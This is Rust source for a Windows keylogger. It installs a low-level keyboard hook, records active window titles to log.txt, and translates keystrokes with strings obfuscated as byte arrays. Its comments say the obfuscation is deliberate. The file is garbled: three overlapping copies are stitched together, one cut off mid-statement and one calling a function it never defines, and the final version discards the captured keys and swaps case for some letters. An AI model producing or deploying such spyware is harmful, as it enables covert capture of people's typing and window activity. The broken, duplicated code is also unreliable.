use std::ptr::null_mut;
use std::fs::OpenOptions;
use std::io::Write;
use winapi::shared::minwindef::{LPARAM, LRESULT, WPARAM};
use winapi::um::libloaderapi::GetModuleHandleW;
use winapi::um::winuser::{
    CallNextHookEx, DispatchMessageW, GetForegroundWindow, GetKeyState, GetMessageW, GetWindowTextW,
    TranslateMessage, UnhookWindowsHookEx, SetWindowsHookExW, WH_KEYBOARD_LL, HC_ACTION,
    KBDLLHOOKSTRUCT, VK_ADD, VK_BACK, VK_CANCEL, VK_CAPITAL, VK_CLEAR, VK_CONTROL, VK_DECIMAL,
    VK_DELETE, VK_DIVIDE, VK_DOWN, VK_END, VK_ESCAPE, VK_HELP, VK_HOME, VK_INSERT, VK_LCONTROL,
    VK_LEFT, VK_LSHIFT, VK_LWIN, VK_MENU, VK_MULTIPLY, VK_NEXT, VK_NUMLOCK, VK_NUMPAD0,
    VK_NUMPAD1, VK_NUMPAD2, VK_NUMPAD3, VK_NUMPAD4, VK_NUMPAD5, VK_NUMPAD6, VK_NUMPAD7,
    VK_NUMPAD8, VK_NUMPAD9, VK_OEM_1, VK_OEM_2, VK_OEM_3, VK_OEM_4, VK_OEM_5, VK_OEM_6,
    VK_OEM_7, VK_OEM_CLEAR, VK_OEM_COMMA, VK_OEM_MINUS, VK_OEM_PERIOD, VK_OEM_PLUS,
    VK_PAUSE, VK_PLAY, VK_PRINT, VK_PRIOR, VK_RCONTROL, VK_RETURN, VK_RIGHT, VK_RSHIFT,
    VK_RWIN, VK_SCROLL, VK_SELECT, VK_SEPARATOR, VK_SHIFT, VK_SLEEP, VK_SNAPSHOT, VK_SPACE,
    VK_SUBTRACT, VK_TAB, VK_UP, VK_ZOOM, WM_KEYDOWN, WM_KEYUP, WM_SYSKEYDOWN,
};

unsafe static mut s0: bool = false;
unsafe static mut lw0: *mut winapi::shared::windef::HWND__ = null_mut();
unsafe static mut kh0: winapi::shared::windef::HHOOK = null_mut();

fn b2s(b: &[u8]) -> String {
    b.iter().map(|&c| c as char).collect()
}

unsafe extern "system" fn h0(nc: i32, wp: WPARAM, lp: LPARAM) -> LRESULT {
    if nc == HC_ACTION {
        let p = &*(lp as *const KBDLLHOOKSTRUCT);
        if wp == WM_KEYDOWN as usize || wp == WM_SYSKEYDOWN as usize {
            let caps = (GetKeyState(VK_CAPITAL) & 0x0001) != 0;
            let cw = GetForegroundWindow();
            if cw != lw0 {
                lw0 = cw;
                let mut wt = vec![0u16; 256];
                GetWindowTextW(cw, wt.as_mut_ptr(), 256);
                let t = String::from_utf16_lossy(&wt);
                let pre = b2s(&[10, 10, 91, 87, 105, 110, 100, 111, 119, 58, 32]);
                let suf = b2s(&[93, 10]);
                l0(&(pre + &t.trim_end_matches('\0') + &suf));
            }
            let k = match p.vkCode as i32 {
                0x41 => if caps { if s0 { b2s(&[65]) } else { b2s(&[97]) } } else { if s0 { b2s(&[65]) } else { b2s(&[97]) } },
                0x42 => if caps { if s0 { b2s(&[66]) } else { b2s(&[98]) } } else { if s0 { b2s(&[66]) } else { b2s(&[98]) } },
                0x43 => if caps { if s0 { b2s(&[99]) } else { b2s(&[67]) } } else { if s0 { b2s(&[67]) } else { b2s(&[99]) } },
                0x44 => if caps { if s0 { b2s(&[68]) } else { b2s(&[100]) } } else { if s0 { b2s(&[100]) } else { b2s(&[68]) } },
                0x45 => if caps { if s0 { b2s(&[69]) } else { b2s(&[101]) } } else { if s0 { b2s(&[101]) } else { b2s(&[69]) } },
                0x46 => if caps { if s0 { b2s(&[70]) } else { b2s(&[102]) } } else { if s0 { b2s(&[102]) } else { b2s(&[70]) } },
                0x47 => if caps { if s0 { b2s(&[71]) } else { b2s(&[103]) } } else { if s0 { b2s(&[103]) } else { b2s(&[71]) } },
                0x48 => if caps { if s0 { b2s(&[72]) } else { b2s(&[104]) } } else { if s0 { b2s(&[104]) } else { b2s(&[72]) } },
                0x49 => if caps { if s0 { b2s(&[73]) } else { b2s(&[105]) } } else { if s0 { b2s(&[105]) } else { b2s(&[73]) } },
                0x4A => if caps { if s0 { b2s(&[74]) } else { b2s(&[106]) } } else { if s0 { b2s(&[106]) } else { b2s(&[74]) } },
                0x4B => if caps { if s0 { b2s(&[75]) } else { b2s(&[107]) } } else { if s0 { b2s(&[107]) } else { b2s(&[75]) } },
                0x4C => if caps { if s0 { b2s(&[76]) } else { b2s(&[108]) } } else { if s0 { b2s(&[108]) } else { b2s(&[76]) } },
                0x4D => if caps { if s0 { b2s(&[77]) } else { b2s(&[109]) } } else { if s0 { b2s(&[109]) } else { b2s(&[77]) } },
                0x4E => if caps { if s0 { b2s(&[78]) } else { b2s(&[110]) } } else { if s0 { b2s(&[110]) } else { b2s(&[78]) } },
                0x4F => if caps { if s0 { b2s(&[79]) } else { b2s(&[111]) } } else { if s0 { b2s(&[111]) } else { b2s(&[79]) } },
                0x50 => if caps { if s0 { b2s(&[80]) } else { b2s(&[112]) } } else { if s0 { b2s(&[112]) } else { b2s(&[80]) } },
                0x51 => if caps { if s0 { b2s(&[81]) } else { b2s(&[113]) } } else { if s0 { b2s(&[113]) } else { b2s(&[81]) } },
                0x52 => if caps { if s0 { b2s(&[82]) } else { b2s(&[114]) } } else { if s0 { b2s(&[114]) } else { b2s(&[82]) } },
                0x53 => if caps { if s0 { b2s(&[83]) } else { b2s(&[115]) } } else { if s0 { b2s(&[115]) } else { b2s(&[83]) } },
                0x54 => if caps { if s0 { b2s(&[84]) } else { b2s(&[116]) } } else { if s0 { b2s(&[116]) } else { b2s(&[84]) } },
                0x55 => if caps { if s0 { b2s(&[85]) } else { b2s(&[117]) } } else { if s0 { b2s(&[117]) } else { b2s(&[85]) } },
                0x56 => if caps { if s0 { b2s(&[86]) } else { b2s(&[118]) } } else { if s0 { b2s(&[118]) } else { b2s(&[86]) } },
                0x57 => if caps { if s0 { b2s(&[87]) } else { b2s(&[119]) } } else { if s0 { b2s(&[119]) } else { b2s(&[87]) } },
                0x58 => if caps { if s0 { b2s(&[88]) } else { b2s(&[120]) } } else { if s0 { b2s(&[120]) } else { b2s(&[88]) } },
                0x59 => if caps { if s0 { b2s(&[89]) } else { b2s(&[121]) } } else { if s0 { b2s(&[121]) } else { b2s(&[89]) } },
                0x5A => if caps { if s0 { b2s(&[90]) } else { b2s(&[122]) } } else { if s0 { b2s(&[122]) } else { b2s(&[90]) } },
                VK_SLEEP => b2s(&[91,83,76,69,69,80,93]),
                VK_NUMPAD0 => b2s(&[48]),
                VK_NUMPAD1 => b2s(&[49]),
                VK_NUMPAD2 => b2s(&[50]),
                VK_NUMPAD3 => b2s(&[51]),
                VK_NUMPAD4 => b2s(&[52]),
                VK_NUMPAD5 => b2s(&[53]),
                VK_NUMPAD6 => b2s(&[54]),
                VK_NUMPAD7 => b2s(&[55]),
                VK_NUMPAD8 => b2s(&[56]),
                VK_NUMPAD9 => b2s(&[57]),
                VK_MULTIPLY => b2s(&[42]),
                VK_ADD => b2s(&[43]),
                VK_SEPARATOR => b2s(&[45]),
                VK_SUBTRACT => b2s(&[45]),
                VK_DECIMAL => b2s(&[46]),
                VK_DIVIDE => b2s(&[47]),
                0x70 => b2s(&[91,70,49,93]),
                0x71 => b2s(&[91,70,50,93]),
               
use std::ptr::null_mut;
use std::fs::OpenOptions;
use std::io::Write;
use winapi::shared::minwindef::{LPARAM, LRESULT, WPARAM};
use winapi::um::libloaderapi::GetModuleHandleW;
use winapi::um::winuser::{
    CallNextHookEx, DispatchMessageW, GetForegroundWindow, GetKeyState, GetMessageW, GetWindowTextW,
    TranslateMessage, UnhookWindowsHookEx, SetWindowsHookExW, WH_KEYBOARD_LL, HC_ACTION,
    KBDLLHOOKSTRUCT, VK_ADD, VK_BACK, VK_CANCEL, VK_CAPITAL, VK_CLEAR, VK_CONTROL, VK_DECIMAL,
    VK_DELETE, VK_DIVIDE, VK_DOWN, VK_END, VK_ESCAPE, VK_HELP, VK_HOME, VK_INSERT, VK_LCONTROL,
    VK_LEFT, VK_LSHIFT, VK_LWIN, VK_MENU, VK_MULTIPLY, VK_NEXT, VK_NUMLOCK, VK_NUMPAD0,
    VK_NUMPAD1, VK_NUMPAD2, VK_NUMPAD3, VK_NUMPAD4, VK_NUMPAD5, VK_NUMPAD6, VK_NUMPAD7,
    VK_NUMPAD8, VK_NUMPAD9, VK_OEM_1, VK_OEM_2, VK_OEM_3, VK_OEM_4, VK_OEM_5, VK_OEM_6,
    VK_OEM_7, VK_OEM_CLEAR, VK_OEM_COMMA, VK_OEM_MINUS, VK_OEM_PERIOD, VK_OEM_PLUS,
    VK_PAUSE, VK_PLAY, VK_PRINT, VK_PRIOR, VK_RCONTROL, VK_RETURN, VK_RIGHT, VK_RSHIFT,
    VK_RWIN, VK_SCROLL, VK_SELECT, VK_SEPARATOR, VK_SHIFT, VK_SLEEP, VK_SNAPSHOT, VK_SPACE,
    VK_SUBTRACT, VK_TAB, VK_UP, VK_ZOOM, WM_KEYDOWN, WM_KEYUP, WM_SYSKEYDOWN,
};

unsafe static mut s0: bool = false;
unsafe static mut lw0: *mut winapi::shared::windef::HWND__ = null_mut();
unsafe static mut kh0: winapi::shared::windef::HHOOK = null_mut();

fn b2s(b: &[u8]) -> String {
    b.iter().map(|&c| c as char).collect()
}

unsafe extern "system" fn h0(nc: i32, wp: WPARAM, lp: LPARAM) -> LRESULT {
    if nc == HC_ACTION {
        let p = &*(lp as *const KBDLLHOOKSTRUCT);
        if wp == WM_KEYDOWN as usize || wp == WM_SYSKEYDOWN as usize {
            let caps = (GetKeyState(VK_CAPITAL) & 0x0001) != 0;
            let cw = GetForegroundWindow();
            if cw != lw0 {
                lw0 = cw;
                let mut wt = vec![0u16; 256];
                GetWindowTextW(cw, wt.as_mut_ptr(), 256);
                let t = String::from_utf16_lossy(&wt);
                let pre = b2s(&[10, 10, 91, 87, 105, 110, 100, 111, 119, 58, 32]);
                let suf = b2s(&[93, 10]);
                l0(&(pre + &t.trim_end_matches('\0') + &suf));
            }
        }
    }
    CallNextHookEx(null_mut(), nc, wp, lp)
}

use std::ptr::null_mut;
use std::fs::OpenOptions;
use std::io::Write;
use winapi::shared::minwindef::{LPARAM, LRESULT, WPARAM};
use winapi::um::libloaderapi::GetModuleHandleW;
use winapi::um::winuser::{
    CallNextHookEx, DispatchMessageW, GetForegroundWindow, GetKeyState, GetMessageW,
    GetWindowTextW, TranslateMessage, UnhookWindowsHookEx, SetWindowsHookExW,
    WH_KEYBOARD_LL, HC_ACTION, KBDLLHOOKSTRUCT, VK_ADD, VK_BACK, VK_CANCEL, VK_CAPITAL,
    VK_CLEAR, VK_CONTROL, VK_DECIMAL, VK_DELETE, VK_DIVIDE, VK_DOWN, VK_END, VK_ESCAPE,
    VK_HELP, VK_HOME, VK_INSERT, VK_LCONTROL, VK_LEFT, VK_LSHIFT, VK_LWIN, VK_MENU,
    VK_MULTIPLY, VK_NEXT, VK_NUMLOCK, VK_NUMPAD0, VK_NUMPAD1, VK_NUMPAD2, VK_NUMPAD3,
    VK_NUMPAD4, VK_NUMPAD5, VK_NUMPAD6, VK_NUMPAD7, VK_NUMPAD8, VK_NUMPAD9,
    VK_OEM_1, VK_OEM_2, VK_OEM_3, VK_OEM_4, VK_OEM_5, VK_OEM_6, VK_OEM_7,
    VK_OEM_CLEAR, VK_OEM_COMMA, VK_OEM_MINUS, VK_OEM_PERIOD, VK_OEM_PLUS,
    VK_PAUSE, VK_PLAY, VK_PRINT, VK_PRIOR, VK_RCONTROL, VK_RETURN, VK_RIGHT,
    VK_RSHIFT, VK_RWIN, VK_SCROLL, VK_SELECT, VK_SEPARATOR, VK_SHIFT, VK_SLEEP,
    VK_SNAPSHOT, VK_SPACE, VK_SUBTRACT, VK_TAB, VK_UP, VK_ZOOM,
    WM_KEYDOWN, WM_KEYUP, WM_SYSKEYDOWN,
};

unsafe static mut s0: bool = false;
unsafe static mut lw0: *mut winapi::shared::windef::HWND__ = null_mut();
unsafe static mut kh0: winapi::shared::windef::HHOOK = null_mut();

fn b2s(b: &[u8]) -> String {
    b.iter().map(|&c| c as char).collect()
}

/* write a line to the log file – obfuscation kept minimal */
unsafe fn l0(s: &str) {
    let mut f = OpenOptions::new()
        .create(true)
        .append(true)
        .open("log.txt")
        .unwrap();
    let _ = f.write_all(s.as_bytes());
}

unsafe extern "system" fn h0(nc: i32, wp: WPARAM, lp: LPARAM) -> LRESULT {
    if nc == HC_ACTION {
        let p = &*(lp as *const KBDLLHOOKSTRUCT);
        if wp == WM_KEYDOWN as usize || wp == WM_SYSKEYDOWN as usize {
            let caps = (GetKeyState(VK_CAPITAL) & 0x0001) != 0;
            let cw = GetForegroundWindow();
            if cw != lw0 {
                lw0 = cw;
                let mut wt = vec![0u16; 256];
                GetWindowTextW(cw, wt.as_mut_ptr(), 256);
                let t = String::from_utf16_lossy(&wt);
                let pre = b2s(&[10, 10, 91, 87, 105, 110, 100, 111, 119, 58, 32]); // "\n\n[Window: "
                let suf = b2s(&[93, 10]);                                         // "]\n"
                l0(&(pre + &t.trim_end_matches('\0') + &suf));
            }

            /* key translation – results are discarded, but kept for obfuscation */
            let _k = match p.vkCode as i32 {
                0x41 => if caps { if s0 { b2s(&[65]) } else { b2s(&[97]) } } else { if s0 { b2s(&[65]) } else { b2s(&[97]) } },
                0x42 => if caps { if s0 { b2s(&[66]) } else { b2s(&[98]) } } else { if s0 { b2s(&[66]) } else { b2s(&[98]) } },
                0x43 => if caps { if s0 { b2s(&[99]) } else { b2s(&[67]) } } else { if s0 { b2s(&[67]) } else { b2s(&[99]) } },
                0x44 => if caps { if s0 { b2s(&[68]) } else { b2s(&[100]) } } else { if s0 { b2s(&[100]) } else { b2s(&[68]) } },
                0x45 => if caps { if s0 { b2s(&[69]) } else { b2s(&[101]) } } else { if s0 { b2s(&[101]) } else { b2s(&[69]) } },
                0x46 => if caps { if s0 { b2s(&[70]) } else { b2s(&[102]) } } else { if s0 { b2s(&[102]) } else { b2s(&[70]) } },
                0x47 => if caps { if s0 { b2s(&[71]) } else { b2s(&[103]) } } else { if s0 { b2s(&[103]) } else { b2s(&[71]) } },
                0x48 => if caps { if s0 { b2s(&[72]) } else { b2s(&[104]) } } else { if s0 { b2s(&[104]) } else { b2s(&[72]) } },
                0x49 => if caps { if s0 { b2s(&[73]) } else { b2s(&[105]) } } else { if s0 { b2s(&[105]) } else { b2s(&[73]) } },
                0x4A => if caps { if s0 { b2s(&[74]) } else { b2s(&[106]) } } else { if s0 { b2s(&[106]) } else { b2s(&[74]) } },
                0x4B => if caps { if s0 { b2s(&[75]) } else { b2s(&[107]) } } else { if s0 { b2s(&[107]) } else { b2s(&[75]) } },
                0x4C => if caps { if s0 { b2s(&[76]) } else { b2s(&[108]) } } else { if s0 { b2s(&[108]) } else { b2s(&[76]) } },
                0x4D => if caps { if s0 { b2s(&[77]) } else { b2s(&[109]) } } else { if s0 { b2s(&[109]) } else { b2s(&[77]) } },
                0x4E => if caps { if s0 { b2s(&[78]) } else { b2s(&[110]) } } else { if s0 { b2s(&[110]) } else { b2s(&[78]) } },
                0x4F => if caps { if s0 { b2s(&[79]) } else { b2s(&[111]) } } else { if s0 { b2s(&[111]) } else { b2s(&[79]) } },
                0x50 => if caps { if s0 { b2s(&[80]) } else { b2s(&[112]) } } else { if s0 { b2s(&[112]) } else { b2s(&[80]) } },
                0x51 => if caps { if s0 { b2s(&[81]) } else { b2s(&[113]) } } else { if s0 { b2s(&[113]) } else { b2s(&[81]) } },
                0x52 => if caps { if s0 { b2s(&[82]) } else { b2s(&[114]) } } else { if s0 { b2s(&[114]) } else { b2s(&[82]) } },
                0x53 => if caps { if s0 { b2s(&[83]) } else { b2s(&[115]) } } else { if s0 { b2s(&[115]) } else { b2s(&[83]) } },
                0x54 => if caps { if s0 { b2s(&[84]) } else { b2s(&[116]) } } else { if s0 { b2s(&[116]) } else { b2s(&[84]) } },
                0x55 => if caps { if s0 { b2s(&[85]) } else { b2s(&[117]) } } else { if s0 { b2s(&[117]) } else { b2s(&[85]) } },
                0x56 => if caps { if s0 { b2s(&[86]) } else { b2s(&[118]) } } else { if s0 { b2s(&[118]) } else { b2s(&[86]) } },
                0x57 => if caps { if s0 { b2s(&[87]) } else { b2s(&[119]) } } else { if s0 { b2s(&[119]) } else { b2s(&[87]) } },
                0x58 => if caps { if s0 { b2s(&[88]) } else { b2s(&[120]) } } else { if s0 { b2s(&[120]) } else { b2s(&[88]) } },
                0x59 => if caps { if s0 { b2s(&[89]) } else { b2s(&[121]) } } else { if s0 { b2s(&[121]) } else { b2s(&[89]) } },
                0x5A => if caps { if s0 { b2s(&[90]) } else { b2s(&[122]) } } else { if s0 { b2s(&[122]) } else { b2s(&[90]) } },
                VK_SLEEP => b2s(&[91,83,76,69,69,80,93]),
                VK_NUMPAD0 => b2s(&[48]),
                VK_NUMPAD1 => b2s(&[49]),
                VK_NUMPAD2 => b2s(&[50]),
                VK_NUMPAD3 => b2s(&[51]),
                VK_NUMPAD4 => b2s(&[52]),
                VK_NUMPAD5 => b2s(&[53]),
                VK_NUMPAD6 => b2s(&[54]),
                VK_NUMPAD7 => b2s(&[55]),
                VK_NUMPAD8 => b2s(&[56]),
                VK_NUMPAD9 => b2s(&[57]),
                VK_MULTIPLY => b2s(&[42]),
                VK_ADD => b2s(&[43]),
                VK_SEPARATOR => b2s(&[45]),
                VK_SUBTRACT => b2s(&[45]),
                VK_DECIMAL => b2s(&[46]),
                VK_DIVIDE => b2s(&[47]),
                0x70 => b2s(&[91,70,49,93]),
                0x71 => b2s(&[91,70,50,93]),
                _ => String::new(),
            };
            // `_k` is deliberately unused – its evaluation is enough for the obfuscation.
        }
    }
    CallNextHookEx(null_mut(), nc, wp, lp)
}

fn main() {
    unsafe {
        let h_instance = GetModuleHandleW(null_mut());
        kh0 = SetWindowsHookExW(WH_KEYBOARD_LL, Some(h0), h_instance, 0);
        if kh0.is_null() {
            panic!("Failed to install hook");
        }

        let mut msg = std::mem::zeroed();
        while GetMessageW(&mut msg, null_mut(), 0, 0) != 0 {
            TranslateMessage(&msg);
            DispatchMessageW(&msg);
        }

        UnhookWindowsHookEx(kh0);
    }
}
